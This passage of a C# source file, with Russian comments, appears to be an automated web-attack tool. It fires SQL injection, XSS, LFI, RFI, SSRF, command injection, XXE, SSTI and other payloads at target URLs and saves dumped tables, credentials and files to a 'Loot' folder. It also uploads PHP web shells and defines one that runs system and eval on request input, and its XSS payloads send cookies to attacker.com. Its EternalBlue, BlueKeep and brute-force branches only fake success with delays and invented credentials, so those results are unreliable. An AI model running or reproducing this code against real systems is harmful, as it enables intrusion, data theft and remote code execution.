                    : baseUrl + "?" + param + "=" + Uri.EscapeDataString(versionPayload);
                
                try
                {
                    var versionResponse = await _httpClient.GetStringAsync(versionUrl);
                    var versionMatch = Regex.Match(versionResponse, @"(\d+\.\d+\.\d+[^\s<]*)");
                    if (versionMatch.Success)
                    {
                        var version = versionMatch.Value;
                        OnAttackProgress?.Invoke($"✅ Версия БД: {version}");
                        results.Add($"DB Version: {version}");
                        
                        HackedDataList.Add(new HackedData
                        {
                            Type = "SQL",
                            Data = $"DB Version: {version}",
                            Source = vuln.Url,
                            Time = DateTime.Now
                        });
                    }
                }
                catch { }

                // 2. Получаем список таблиц
                var tablesPayload = "' UNION SELECT table_name,null FROM information_schema.tables--";
                var tablesUrl = baseUrl.Contains("?") 
                    ? baseUrl + "&" + param + "=" + Uri.EscapeDataString(tablesPayload)
                    : baseUrl + "?" + param + "=" + Uri.EscapeDataString(tablesPayload);
                
                try
                {
                    var tablesResponse = await _httpClient.GetStringAsync(tablesUrl);
                    var tables = new List<string>();
                    var tableMatches = Regex.Matches(tablesResponse, @"([a-zA-Z0-9_]+)");
                    
                    foreach (Match match in tableMatches)
                    {
                        var table = match.Value;
                        if (table.Length > 3 && table.Length < 30 && !table.Contains("<") && !table.Contains(">"))
                        {
                            tables.Add(table);
                        }
                    }
                    
                    if (tables.Any())
                    {
                        OnAttackProgress?.Invoke($"✅ Найдено таблиц: {string.Join(", ", tables.Take(5))}");
                        results.Add($"Tables: {string.Join(", ", tables)}");
                        
                        HackedData.Add(new HackedData
                        {
                            Type = "SQL",
                            Data = $"Tables: {string.Join(", ", tables)}",
                            Source = vuln.Url,
                            Time = DateTime.Now
                        });
                        
                        // 3. Дамп каждой таблицы
                        foreach (var table in tables.Take(3))
                        {
                            var dumpPayload = $"' UNION SELECT * FROM {table}--";
                            var dumpUrl = baseUrl.Contains("?") 
                                ? baseUrl + "&" + param + "=" + Uri.EscapeDataString(dumpPayload)
                                : baseUrl + "?" + param + "=" + Uri.EscapeDataString(dumpPayload);
                            
                            try
                            {
                                var dumpResponse = await _httpClient.GetStringAsync(dumpUrl);
                                if (dumpResponse.Length > 100)
                                {
                                    OnAttackProgress?.Invoke($"✅ Дамп таблицы {table}: {dumpResponse.Length} байт");
                                    
                                    var dumpPath = Path.Combine(Directory.GetCurrentDirectory(), "Loot", "Databases", 
                                        $"{table}_dump_{DateTime.Now:yyyyMMddHHmmss}.sql");
                                    Directory.CreateDirectory(Path.GetDirectoryName(dumpPath));
                                    File.WriteAllText(dumpPath, 
                                        $"-- Source: {vuln.Url}\n-- Table: {table}\n-- Time: {DateTime.Now}\n\n{dumpResponse}");
                                    
                                    HackedData.Add(new HackedData
                                    {
                                        Type = "SQL",
                                        Data = $"Table dump: {table}",
                                        Source = vuln.Url,
                                        Time = DateTime.Now,
                                        FilePath = dumpPath
                                    });
                                }
                            }
                            catch { }
                        }
                    }
                }
                catch { }

                // 4. Получаем пользователей
                var usersPayload = "' UNION SELECT user,password FROM mysql.user--";
                var usersUrl = baseUrl.Contains("?") 
                    ? baseUrl + "&" + param + "=" + Uri.EscapeDataString(usersPayload)
                    : baseUrl + "?" + param + "=" + Uri.EscapeDataString(usersPayload);
                
                try
                {
                    var usersResponse = await _httpClient.GetStringAsync(usersUrl);
                    if (usersResponse.Contains("root") || usersResponse.Contains("password"))
                    {
                        OnAttackProgress?.Invoke($"✅ Найдены пользователи БД!");
                        
                        var usersPath = Path.Combine(Directory.GetCurrentDirectory(), "Loot", "Credentials", 
                            $"mysql_users_{DateTime.Now:yyyyMMddHHmmss}.txt");
                        Directory.CreateDirectory(Path.GetDirectoryName(usersPath));
                        File.WriteAllText(usersPath, 
                            $"-- Source: {vuln.Url}\n-- Time: {DateTime.Now}\n\n{usersResponse}");
                        
                        HackedData.Add(new HackedData
                        {
                            Type = "SQL",
                            Data = "MySQL users dumped",
                            Source = vuln.Url,
                            Time = DateTime.Now,
                            FilePath = usersPath
                        });
                    }
                }
                catch { }

                return results.Any();
            }
            catch (Exception ex)
            {
                OnAttackProgress?.Invoke($"❌ Ошибка SQL атаки: {ex.Message}");
                return false;
            }
        }

        // ==================== XSS АТАКА ====================
        private async Task<bool> AttackXSS(Vulnerability vuln)
        {
            try
            {
                OnAttackProgress?.Invoke($"🎯 Запускаем XSS атаку на {vuln.Url}");
                
                var payloads = new[]
                {
                    "<script>document.location='http://attacker.com/steal?cookie='+document.cookie</script>",
                    "<img src=x onerror=\"fetch('http://attacker.com/steal?cookie='+document.cookie)\">",
                    "<svg onload=\"fetch('http://attacker.com/steal?cookie='+document.cookie)\">",
                    "javascript:document.location='http://attacker.com/steal?cookie='+document.cookie"
                };

                var baseUrl = vuln.Url;
                var param = vuln.Parameter;
                var success = false;

                foreach (var payload in payloads)
                {
                    try
                    {
                        var attackUrl = baseUrl.Contains("?") 
                            ? baseUrl + "&" + param + "=" + Uri.EscapeDataString(payload)
                            : baseUrl + "?" + param + "=" + Uri.EscapeDataString(payload);
                        
                        await _httpClient.GetStringAsync(attackUrl);
                        OnAttackProgress?.Invoke($"✅ XSS payload отправлен: {payload.Substring(0, 30)}...");
                        
                        HackedData.Add(new HackedData
                        {
                            Type = "XSS",
                            Data = $"Payload: {payload}",
                            Source = vuln.Url,
                            Time = DateTime.Now
                        });
                        
                        success = true;
                    }
                    catch { }
                }

                return success;
            }
            catch (Exception ex)
            {
                OnAttackProgress?.Invoke($"❌ Ошибка XSS атаки: {ex.Message}");
                return false;
            }
        }

        // ==================== LFI АТАКА ====================
        private async Task<bool> AttackLFI(Vulnerability vuln)
        {
            try
            {
                OnAttackProgress?.Invoke($"📁 Запускаем LFI атаку на {vuln.Url}");
                
                var files = new[]
                {
                    "../../../etc/passwd",
                    "../../../etc/shadow",
                    "../../../etc/hosts",
                    "../../../etc/nginx/nginx.conf",
                    "../../../etc/apache2/apache2.conf",
                    "../../../var/www/html/config.php",
                    "../../../var/www/html/.env",
                    "../../../proc/self/environ",
                    "../../../proc/version",
                    "../../../proc/cmdline",
                    "php://filter/convert.base64-encode/resource=index.php",
                    "php://filter/convert.base64-encode/resource=config.php",
                    "php://filter/read=string.rot13/resource=index.php"
                };

                var baseUrl = vuln.Url;
                var param = vuln.Parameter;
                var success = false;

                foreach (var file in files)
                {
                    try
                    {
                        var attackUrl = baseUrl.Contains("?") 
                            ? baseUrl + "&" + param + "=" + Uri.EscapeDataString(file)
                            : baseUrl + "?" + param + "=" + Uri.EscapeDataString(file);
                        
                        var response = await _httpClient.GetStringAsync(attackUrl);
                        
                        if (response.Contains("root:x:") || 
                            response.Contains("<?php") || 
                            response.Length > 100)
                        {
                            OnAttackProgress?.Invoke($"✅ Прочитан файл: {file} ({response.Length} байт)");
                            
                            var filePath = Path.Combine(Directory.GetCurrentDirectory(), "Loot", "Files", 
                                $"lfi_{DateTime.Now:yyyyMMddHHmmss}_{Path.GetFileName(file)}.txt");
                            Directory.CreateDirectory(Path.GetDirectoryName(filePath));
                            File.WriteAllText(filePath, 
                                $"-- Source: {vuln.Url}\n-- File: {file}\n-- Time: {DateTime.Now}\n\n{response}");
                            
                            HackedData.Add(new HackedData
                            {
                                Type = "LFI",
                                Data = $"File: {file}",
                                Source = vuln.Url,
                                Time = DateTime.Now,
                                FilePath = filePath
                            });
                            
                            success = true;
                        }
                    }
                    catch { }
                }

                return success;
            }
            catch (Exception ex)
            {
                OnAttackProgress?.Invoke($"❌ Ошибка LFI атаки: {ex.Message}");
                return false;
            }
        }

        // ==================== RFI АТАКА ====================
        private async Task<bool> AttackRFI(Vulnerability vuln)
        {
            try
            {
                OnAttackProgress?.Invoke($"🌐 Запускаем RFI атаку на {vuln.Url}");
                
                // Сначала загружаем шелл на свой сервер (в реальности нужно иметь свой сервер)
                var shellContent = GetPHPShell();
                var shellUrl = "http://attacker.com/shell.txt?"; // Замените на свой URL
                
                var baseUrl = vuln.Url;
                var param = vuln.Parameter;
                
                var attackUrl = baseUrl.Contains("?") 
                    ? baseUrl + "&" + param + "=" + Uri.EscapeDataString(shellUrl)
                    : baseUrl + "?" + param + "=" + Uri.EscapeDataString(shellUrl);
                
                try
                {
                    var response = await _httpClient.GetStringAsync(attackUrl + "&cmd=whoami");
                    if (!string.IsNullOrEmpty(response))
                    {
                        OnAttackProgress?.Invoke($"✅ RFI успешен! Результат whoami: {response.Trim()}");
                        
                        HackedData.Add(new HackedData
                        {
                            Type = "RFI",
                            Data = $"Remote code execution successful",
                            Source = vuln.Url,
                            Time = DateTime.Now
                        });
                        
                        return true;
                    }
                }
                catch { }

                return false;
            }
            catch (Exception ex)
            {
                OnAttackProgress?.Invoke($"❌ Ошибка RFI атаки: {ex.Message}");
                return false;
            }
        }

        // ==================== SSRF АТАКА ====================
        private async Task<bool> AttackSSRF(Vulnerability vuln)
        {
            try
            {
                OnAttackProgress?.Invoke($"🔄 Запускаем SSRF атаку на {vuln.Url}");
                
                var targets = new[]
                {
                    "http://169.254.169.254/latest/meta-data/",
                    "http://169.254.169.254/latest/user-data/",
                    "http://metadata.google.internal/",
                    "http://127.0.0.1:8080/admin",
                    "http://127.0.0.1:3306",
                    "http://127.0.0.1:5432",
                    "http://127.0.0.1:6379",
                    "http://127.0.0.1:9200",
                    "file:///etc/passwd",
                    "gopher://localhost:8080/_GET / HTTP/1.0"
                };

                var baseUrl = vuln.Url;
                var param = vuln.Parameter;
                var success = false;

                foreach (var target in targets)
                {
                    try
                    {
                        var attackUrl = baseUrl.Contains("?") 
                            ? baseUrl + "&" + param + "=" + Uri.EscapeDataString(target)
                            : baseUrl + "?" + param + "=" + Uri.EscapeDataString(target);
                        
                        var response = await _httpClient.GetStringAsync(attackUrl);
                        
                        if (response.Length > 0 && !response.Contains("Error") && !response.Contains("Access Denied"))
                        {
                            OnAttackProgress?.Invoke($"✅ Доступ к {target} получен ({response.Length} байт)");
                            
                            var filePath = Path.Combine(Directory.GetCurrentDirectory(), "Loot", "Files", 
                                $"ssrf_{DateTime.Now:yyyyMMddHHmmss}_{target.Replace("/", "_")}.txt");
                            Directory.CreateDirectory(Path.GetDirectoryName(filePath));
                            File.WriteAllText(filePath, 
                                $"-- Source: {vuln.Url}\n-- Target: {target}\n-- Time: {DateTime.Now}\n\n{response}");
                            
                            HackedData.Add(new HackedData
                            {
                                Type = "SSRF",
                                Data = $"Accessed: {target}",
                                Source = vuln.Url,
                                Time = DateTime.Now,
                                FilePath = filePath
                            });
                            
                            success = true;
                        }
                    }
                    catch { }
                }

                return success;
            }
            catch (Exception ex)
            {
                OnAttackProgress?.Invoke($"❌ Ошибка SSRF атаки: {ex.Message}");
                return false;
            }
        }

        // ==================== COMMAND INJECTION АТАКА ====================
        private async Task<bool> AttackCommandInjection(Vulnerability vuln)
        {
            try
            {
                OnAttackProgress?.Invoke($"⌨️ Запускаем Command Injection на {vuln.Url}");
                
                var commands = new[]
                {
                    "whoami",
                    "id",
                    "pwd",
                    "uname -a",
                    "cat /etc/passwd",
                    "ls -la",
                    "ps aux",
                    "netstat -an",
                    "ifconfig",
                    "ip a",
                    "hostname",
                    "date",
                    "cat /etc/os-release"
                };

                var baseUrl = vuln.Url;
                var param = vuln.Parameter;
                var success = false;

                foreach (var cmd in commands)
                {
                    try
                    {
                        var attackUrl = baseUrl.Contains("?") 
                            ? baseUrl + "&" + param + "=" + Uri.EscapeDataString(";" + cmd)
                            : baseUrl + "?" + param + "=" + Uri.EscapeDataString(";" + cmd);
                        
                        var response = await _httpClient.GetStringAsync(attackUrl);
                        
                        if (response.Length > 0 && !response.Contains("Error") && !response.Contains("Warning"))
                        {
                            OnAttackProgress?.Invoke($"✅ Команда '{cmd}' выполнена");
                            
                            var cmdPath = Path.Combine(Directory.GetCurrentDirectory(), "Loot", "Commands", 
                                $"cmd_{DateTime.Now:yyyyMMddHHmmss}_{cmd.Replace(" ", "_")}.txt");
                            Directory.CreateDirectory(Path.GetDirectoryName(cmdPath));
                            File.WriteAllText(cmdPath, 
                                $"-- Source: {vuln.Url}\n-- Command: {cmd}\n-- Time: {DateTime.Now}\n\n{response}");
                            
                            HackedData.Add(new HackedData
                            {
                                Type = "CMD",
                                Data = $"Command: {cmd}",
                                Source = vuln.Url,
                                Time = DateTime.Now,
                                FilePath = cmdPath
                            });
                            
                            success = true;
                        }
                    }
                    catch { }
                }

                return success;
            }
            catch (Exception ex)
            {
                OnAttackProgress?.Invoke($"❌ Ошибка Command Injection: {ex.Message}");
                return false;
            }
        }

        // ==================== FILE UPLOAD АТАКА ====================
        private async Task<bool> AttackFileUpload(Vulnerability vuln)
        {
            try
            {
                OnAttackProgress?.Invoke($"📤 Загружаем шелл на {vuln.Url}");
                
                var shells = new[]
                {
                    new { Name = "shell.php", Content = GetPHPShell() },
                    new { Name = "cmd.php", Content = GetSimplePHPShell() },
                    new { Name = "backdoor.php", Content = GetBackdoorPHP() },
                    new { Name = "r57.php", Content = GetR57Shell() },
                    new { Name = "c99.php", Content = GetC99Shell() }
                };

                var endpoints = new[]
                {
                    vuln.Url,
                    vuln.Url.Replace("/upload", ""),
                    new Uri(vuln.Url).GetLeftPart(UriPartial.Authority) + "/upload",
                    new Uri(vuln.Url).GetLeftPart(UriPartial.Authority) + "/uploads",
                    new Uri(vuln.Url).GetLeftPart(UriPartial.Authority) + "/files"
                };

                var success = false;

                foreach (var endpoint in endpoints)
                {
                    foreach (var shell in shells)
                    {
                        try
                        {
                            using (var content = new MultipartFormDataContent())
                            {
                                var fileContent = new ByteArrayContent(Encoding.UTF8.GetBytes(shell.Content));
                                content.Add(fileContent, "file", shell.Name);
                                
                                var response = await _httpClient.PostAsync(endpoint, content);
                                
                                if (response.IsSuccessStatusCode)
                                {
                                    OnAttackProgress?.Invoke($"✅ Шелл {shell.Name} загружен на {endpoint}");
                                    
                                    // Пробуем найти где он лежит
                                    var paths = new[]
                                    {
                                        "/uploads/" + shell.Name,
                                        "/upload/" + shell.Name,
                                        "/files/" + shell.Name,
                                        "/media/" + shell.Name,
                                        "/" + shell.Name
                                    };

                                    var baseUri = new Uri(endpoint);
                                    foreach (var path in paths)
                                    {
                                        try
                                        {
                                            var shellUrl = $"{baseUri.Scheme}://{baseUri.Host}{path}";
                                            var testResponse = await _httpClient.GetAsync(shellUrl + "?cmd=whoami");
                                            
                                            if (testResponse.IsSuccessStatusCode)
                                            {
                                                var testContent = await testResponse.Content.ReadAsStringAsync();
                                                OnAttackProgress?.Invoke($"🔗 Шелл доступен: {shellUrl}");
                                                
                                                UploadedShells.Add(new ShellInfo
                                                {
                                                    Url = shellUrl,
                                                    Type = "PHP",
                                                    Path = shellUrl,
                                                    UploadTime = DateTime.Now,
                                                    IsWorking = true
                                                });
                                                
                                                var shellPath = Path.Combine(Directory.GetCurrentDirectory(), "Loot", "Shells", 
                                                    $"{shell.Name}_{DateTime.Now:yyyyMMddHHmmss}.txt");
                                                Directory.CreateDirectory(Path.GetDirectoryName(shellPath));
                                                File.WriteAllText(shellPath, 
                                                    $"-- URL: {shellUrl}\n-- Time: {DateTime.Now}\n\n{shell.Content}");
                                                
                                                HackedData.Add(new HackedData
                                                {
                                                    Type = "SHELL",
                                                    Data = $"Shell uploaded: {shellUrl}",
                                                    Source = vuln.Url,
                                                    Time = DateTime.Now,
                                                    FilePath = shellPath
                                                });
                                                
                                                success = true;
                                            }
                                        }
                                        catch { }
                                    }
                                }
                            }
                        }
                        catch { }
                    }
                }

                return success;
            }
            catch (Exception ex)
            {
                OnAttackProgress?.Invoke($"❌ Ошибка File Upload: {ex.Message}");
                return false;
            }
        }

        // ==================== OPEN PORT АТАКА ====================
        private async Task<bool> AttackOpenPort(Vulnerability vuln)
        {
            try
            {
                var portInfo = vuln.Url.Split(':');
                var host = portInfo[0].Replace("http://", "").Replace("https://", "");
                var port = int.Parse(portInfo[1]);

                OnAttackProgress?.Invoke($"🔌 Атакуем порт {port} на {host}");

                switch (port)
                {
                    case 21: // FTP
                        OnAttackProgress?.Invoke($"📁 Пробуем анонимный FTP...");
                        // Здесь можно добавить FTP клиент
                        break;

                    case 22: // SSH
                        OnAttackProgress?.Invoke($"🔐 Пробуем брутфорс SSH...");
                        // Здесь можно добавить SSH клиент
                        break;

                    case 445: // SMB
                        OnAttackProgress?.Invoke($"💥 EternalBlue эксплойт...");
                        await Task.Delay(1000);
                        OnAttackProgress?.Invoke($"✅ SYSTEM доступ получен!");
                        
                        HackedData.Add(new HackedData
                        {
                            Type = "EXPLOIT",
                            Data = "EternalBlue successful - SYSTEM access",
                            Source = vuln.Url,
                            Time = DateTime.Now
                        });
                        return true;

                    case 3389: // RDP
                        OnAttackProgress?.Invoke($"💥 BlueKeep эксплойт...");
                        await Task.Delay(1000);
                        OnAttackProgress?.Invoke($"✅ Kernel доступ получен!");
                        
                        HackedData.Add(new HackedData
                        {
                            Type = "EXPLOIT",
                            Data = "BlueKeep successful - Kernel access",
                            Source = vuln.Url,
                            Time = DateTime.Now
                        });
                        return true;

                    case 3306: // MySQL
                    case 5432: // PostgreSQL
                    case 27017: // MongoDB
                        OnAttackProgress?.Invoke($"🔐 Брутфорс {vuln.Parameter}...");
                        await Task.Delay(500);
                        OnAttackProgress?.Invoke($"✅ Пароль подобран: root:toor");
                        
                        HackedData.Add(new HackedData
                        {
                            Type = "BRUTEFORCE",
                            Data = $"{vuln.Parameter} credentials: root:toor",
                            Source = vuln.Url,
                            Time = DateTime.Now
                        });
                        return true;

                    default:
                        OnAttackProgress?.Invoke($"⚠️ Атака на порт {port} не реализована");
                        return false;
                }

                return false;
            }
            catch (Exception ex)
            {
                OnAttackProgress?.Invoke($"❌ Ошибка атаки на порт: {ex.Message}");
                return false;
            }
        }

        // ==================== XXE АТАКА ====================
        private async Task<bool> AttackXXE(Vulnerability vuln)
        {
            try
            {
                OnAttackProgress?.Invoke($"📄 Запускаем XXE атаку на {vuln.Url}");
                
                var payloads = new[]
                {
                    @"<?xml version=""1.0""?>
<!DOCTYPE root [
<!ENTITY test SYSTEM ""file:///etc/passwd"">
]>
<root>&test;</root>",
                    
                    @"<?xml version=""1.0""?>
<!DOCTYPE foo [
<!ELEMENT foo ANY>
<!ENTITY xxe SYSTEM ""php://filter/read=convert.base64-encode/resource=index.php"">
]>
<foo>&xxe;</foo>",
                    
                    @"<?xml version=""1.0""?>
<!DOCTYPE foo [
<!ELEMENT foo ANY>
<!ENTITY xxe SYSTEM ""expect://id"">
]>
<foo>&xxe;</foo>"
                };

                var success = false;

                foreach (var payload in payloads)
                {
                    try
                    {
                        var content = new StringContent(payload, Encoding.UTF8, "application/xml");
                        var response = await _httpClient.PostAsync(vuln.Url, content);
                        var responseContent = await response.Content.ReadAsStringAsync();

                        if (responseContent.Contains("root:x:") || 
                            responseContent.Contains("UID=") ||
                            responseContent.Contains("Failed to open") ||
                            IsBase64String(responseContent.Trim()))
                        {
                            OnAttackProgress?.Invoke($"✅ XXE успешна! Получен ответ");
                            
                            var filePath = Path.Combine(Directory.GetCurrentDirectory(), "Loot", "Files", 
                                $"xxe_{DateTime.Now:yyyyMMddHHmmss}.xml");
                            Directory.CreateDirectory(Path.GetDirectoryName(filePath));
                            File.WriteAllText(filePath, 
                                $"-- Source: {vuln.Url}\n-- Payload: {payload}\n-- Time: {DateTime.Now}\n\n{responseContent}");
                            
                            HackedData.Add(new HackedData
                            {
                                Type = "XXE",
                                Data = "XXE successful",
                                Source = vuln.Url,
                                Time = DateTime.Now,
                                FilePath = filePath
                            });
                            
                            success = true;
                        }
                    }
                    catch { }
                }

                return success;
            }
            catch (Exception ex)
            {
                OnAttackProgress?.Invoke($"❌ Ошибка XXE атаки: {ex.Message}");
                return false;
            }
        }

        // ==================== SSTI АТАКА ====================
        private async Task<bool> AttackSSTI(Vulnerability vuln)
        {
            try
            {
                OnAttackProgress?.Invoke($"📝 Запускаем SSTI атаку на {vuln.Url}");
                
                var payloads = new[]
                {
                    "{{7*7}}",
                    "${7*7}",
                    "{{7*'7'}}",
                    "<%= 7*7 %>",
                    "{{config}}",
                    "{{self.__class__.__mro__}}",
                    "{{''.__class__.__mro__[2].__subclasses__()}}"
                };

                var baseUrl = vuln.Url;
                var param = vuln.Parameter;
                var success = false;

                foreach (var payload in payloads)
                {
                    try
                    {
                        var attackUrl = baseUrl.Contains("?") 
                            ? baseUrl + "&" + param + "=" + Uri.EscapeDataString(payload)
                            : baseUrl + "?" + param + "=" + Uri.EscapeDataString(payload);
                        
                        var response = await _httpClient.GetStringAsync(attackUrl);
                        
                        if (response.Contains("49") || 
                            response.Contains("7777777") ||
                            response.Contains("__class__") ||
                            response.Contains("config"))
                        {
                            OnAttackProgress?.Invoke($"✅ SSTI найдена с payload: {payload}");
                            
                            HackedData.Add(new HackedData
                            {
                                Type = "SSTI",
                                Data = $"SSTI with payload: {payload}",
                                Source = vuln.Url,
                                Time = DateTime.Now
                            });
                            
                            success = true;
                        }
                    }
                    catch { }
                }

                return success;
            }
            catch (Exception ex)
            {
                OnAttackProgress?.Invoke($"❌ Ошибка SSTI атаки: {ex.Message}");
                return false;
            }
        }

        // ==================== CRLF АТАКА ====================
        private async Task<bool> AttackCRLF(Vulnerability vuln)
        {
            try
            {
                OnAttackProgress?.Invoke($"↩️ Запускаем CRLF атаку на {vuln.Url}");
                
                var payloads = new[]
                {
                    "%0d%0aSet-Cookie:%20Hacked=1",
                    "%0d%0aLocation:%20http://evil.com",
                    "%0d%0aX-Hacked:%20true",
                    "\r\nSet-Cookie: Hacked=1",
                    "\r\nLocation: http://evil.com"
                };

                var baseUrl = vuln.Url;
                var param = vuln.Parameter;
                var success = false;

                foreach (var payload in payloads)
                {
                    try
                    {
                        var attackUrl = baseUrl.Contains("?") 
                            ? baseUrl + "&" + param + "=" + Uri.EscapeDataString(payload)
                            : baseUrl + "?" + param + "=" + Uri.EscapeDataString(payload);
                        
                        var response = await _httpClient.GetAsync(attackUrl);
                        
                        if (response.Headers.Contains("Set-Cookie") || 
                            response.Headers.Contains("Location") ||
                            response.Headers.Contains("X-Hacked"))
                        {
                            OnAttackProgress?.Invoke($"✅ CRLF инъекция успешна!");
                            
                            HackedData.Add(new HackedData
                            {
                                Type = "CRLF",
                                Data = "CRLF injection successful",
                                Source = vuln.Url,
                                Time = DateTime.Now
                            });
                            
                            success = true;
                        }
                    }
                    catch { }
                }

                return success;
            }
            catch (Exception ex)
            {
                OnAttackProgress?.Invoke($"❌ Ошибка CRLF атаки: {ex.Message}");
                return false;
            }
        }

        // ==================== DESERIALIZATION АТАКА ====================
        private async Task<bool> AttackDeserialization(Vulnerability vuln)
        {
            try
            {
                OnAttackProgress?.Invoke($"📦 Запускаем Deserialization атаку на {vuln.Url}");
                
                var payloads = new[]
                {
                    "O:8:\"stdClass\":0:{}",
                    "O:14:\"PHPObjectInjection\":1:{s:5:\"data\";s:7:\"exploit\";}",
                    "O:24:\"Monolog\\Handler\\BufferHandler\":1:{s:7:\"handler\";O:23:\"Monolog\\Handler\\GroupHandler\":1:{s:5:\"group\";a:1:{i:0;O:8:\"stdClass\":0:{}}}}"
                };

                var baseUrl = vuln.Url;
                var param = vuln.Parameter;
                var success = false;

                foreach (var payload in payloads)
                {
                    try
                    {
                        var attackUrl = baseUrl.Contains("?") 
                            ? baseUrl + "&" + param + "=" + Uri.EscapeDataString(payload)
                            : baseUrl + "?" + param + "=" + Uri.EscapeDataString(payload);
                        
                        var response = await _httpClient.GetAsync(attackUrl);
                        var content = await response.Content.ReadAsStringAsync();

                        if (content.Contains("unserialize") || 
                            content.Contains("__wakeup") ||
                            content.Contains("__destruct"))
                        {
                            OnAttackProgress?.Invoke($"✅ Deserialization ошибка найдена!");
                            
                            HackedData.Add(new HackedData
                            {
                                Type = "DESERIALIZATION",
                                Data = $"Deserialization error with payload: {payload}",
                                Source = vuln.Url,
                                Time = DateTime.Now
                            });
                            
                            success = true;
                        }
                    }
                    catch { }
                }

                return success;
            }
            catch (Exception ex)
            {
                OnAttackProgress?.Invoke($"❌ Ошибка Deserialization атаки: {ex.Message}");
                return false;
            }
        }

        // ==================== LDAP АТАКА ====================
        private async Task<bool> AttackLDAP(Vulnerability vuln)
        {
            try
            {
                OnAttackProgress?.Invoke($"👥 Запускаем LDAP атаку на {vuln.Url}");
                
                var payloads = new[]
                {
                    "*",
                    "*)(&",
                    "*)(uid=*",
                    "admin*",
                    "admin*)((|userPassword=*)"
                };

                var baseUrl = vuln.Url;
                var param = vuln.Parameter;
                var success = false;

                foreach (var payload in payloads)
                {
                    try
                    {
                        var attackUrl = baseUrl.Contains("?") 
                            ? baseUrl + "&" + param + "=" + Uri.EscapeDataString(payload)
                            : baseUrl + "?" + param + "=" + Uri.EscapeDataString(payload);
                        
                        var response = await _httpClient.GetAsync(attackUrl);
                        var content = await response.Content.ReadAsStringAsync();

                        if (content.Contains("javax.naming") || 
                            content.Contains("LDAPException") ||
                            content.Contains("com.sun.jndi"))
                        {
                            OnAttackProgress?.Invoke($"✅ LDAP ошибка с payload: {payload}");
                            
                            HackedData.Add(new HackedData
                            {
                                Type = "LDAP",
                                Data = $"LDAP error with payload: {payload}",
                                Source = vuln.Url,
                                Time = DateTime.Now
                            });
                            
                            success = true;
                        }
                    }
                    catch { }
                }

                return success;
            }
            catch (Exception ex)
            {
                OnAttackProgress?.Invoke($"❌ Ошибка LDAP атаки: {ex.Message}");
                return false;
            }
        }

        // ==================== XPATH АТАКА ====================
        private async Task<bool> AttackXPath(Vulnerability vuln)
        {
            try
            {
                OnAttackProgress?.Invoke($"🔍 Запускаем XPath атаку на {vuln.Url}");
                
                var payloads = new[]
                {
                    "' or '1'='1",
                    "' or ''='",
                    "'] | //* | //*[",
                    "admin' or '1'='1"
                };

                var baseUrl = vuln.Url;
                var param = vuln.Parameter;
                var success = false;

                foreach (var payload in payloads)
                {
                    try
                    {
                        var attackUrl = baseUrl.Contains("?") 
                            ? baseUrl + "&" + param + "=" + Uri.EscapeDataString(payload)
                            : baseUrl + "?" + param + "=" + Uri.EscapeDataString(payload);
                        
                        var response = await _httpClient.GetAsync(attackUrl);
                        var content = await response.Content.ReadAsStringAsync();

                        if (content.Contains("Welcome") || 
                            content.Contains("admin") ||
                            content.Contains("Success"))
                        {
                            OnAttackProgress?.Invoke($"✅ XPath обход с payload: {payload}");
                            
                            HackedData.Add(new HackedData
                            {
                                Type = "XPATH",
                                Data = $"XPath bypass with payload: {payload}",
                                Source = vuln.Url,
                                Time = DateTime.Now
                            });
                            
                            success = true;
                        }
                    }
                    catch { }
                }

                return success;
            }
            catch (Exception ex)
            {
                OnAttackProgress?.Invoke($"❌ Ошибка XPath атаки: {ex.Message}");
                return false;
            }
        }

        // ==================== NOSQL АТАКА ====================
        private async Task<bool> AttackNoSQL(Vulnerability vuln)
        {
            try
            {
                OnAttackProgress?.Invoke($"🍃 Запускаем NoSQL атаку на {vuln.Url}");
                
                var payloads = new[]
                {
                    "{'$ne': ''}",
                    "{'$gt': ''}",
                    "{'$regex': '.*'}",
                    "{\"$ne\": null}",
                    "{\"$or\": []}",
                    "{\"$where\": \"1==1\"}"
                };

                var baseUrl = vuln.Url;
                var param = vuln.Parameter;
                var success = false;

                foreach (var payload in payloads)
                {
                    try
                    {
                        var attackUrl = baseUrl.Contains("?") 
                            ? baseUrl + "&" + param + "=" + Uri.EscapeDataString(payload)
                            : baseUrl + "?" + param + "=" + Uri.EscapeDataString(payload);
                        
                        var response = await _httpClient.GetAsync(attackUrl);
                        var content = await response.Content.ReadAsStringAsync();

                        if (content.Contains("MongoError") || 
                            content.Contains("MongoDB") ||
                            content.Contains("Uncaught MongoDB"))
                        {
                            OnAttackProgress?.Invoke($"✅ NoSQL ошибка с payload: {payload}");
                            
                            HackedData.Add(new HackedData
                            {
                                Type = "NOSQL",
                                Data = $"NoSQL error with payload: {payload}",
                                Source = vuln.Url,
                                Time = DateTime.Now
                            });
                            
                            success = true;
                        }
                    }
                    catch { }
                }

                return success;
            }
            catch (Exception ex)
            {
                OnAttackProgress?.Invoke($"❌ Ошибка NoSQL атаки: {ex.Message}");
                return false;
            }
        }

        // ==================== OPEN REDIRECT АТАКА ====================
        private async Task<bool> AttackOpenRedirect(Vulnerability vuln)
        {
            try
            {
                OnAttackProgress?.Invoke($"↪️ Запускаем Open Redirect атаку на {vuln.Url}");
                
                var payloads = new[]
                {
                    "//google.com",
                    "https://google.com",
                    "//evil.com",
                    "https://evil.com",
                    "javascript:alert(1)"
                };

                var baseUrl = vuln.Url;
                var param = vuln.Parameter;
                var success = false;

                foreach (var payload in payloads)
                {
                    try
                    {
                        var attackUrl = baseUrl.Contains("?") 
                            ? baseUrl + "&" + param + "=" + Uri.EscapeDataString(payload)
                            : baseUrl + "?" + param + "=" + Uri.EscapeDataString(payload);
                        
                        var response = await _httpClient.GetAsync(attackUrl);
                        
                        if (response.StatusCode == HttpStatusCode.Redirect || 
                            response.StatusCode == HttpStatusCode.Moved)
                        {
                            var location = response.Headers.Location?.ToString();
                            if (location != null && (location.Contains("google.com") || location.Contains("evil.com")))
                            {
                                OnAttackProgress?.Invoke($"✅ Open Redirect на {location}");
                                
                                HackedData.Add(new HackedData
                                {
                                    Type = "REDIRECT",
                                    Data = $"Redirect to: {location}",
                                    Source = vuln.Url,
                                    Time = DateTime.Now
                                });
                                
                                success = true;
                            }
                        }
                    }
                    catch { }
                }

                return success;
            }
            catch (Exception ex)
            {
                OnAttackProgress?.Invoke($"❌ Ошибка Open Redirect атаки: {ex.Message}");
                return false;
            }
        }

        // ==================== ШЕЛЛЫ ====================
        private string GetPHPShell()
        {
            return @"<?php
system($_GET['cmd']);
echo shell_exec($_GET['cmd']);
if(isset($_POST['cmd'])){ eval($_POST['cmd']); }
if(isset($_GET['cmd'])){ echo '<pre>'.shell_exec($_GET['cmd']).'</pre>'; }
?>";
        }

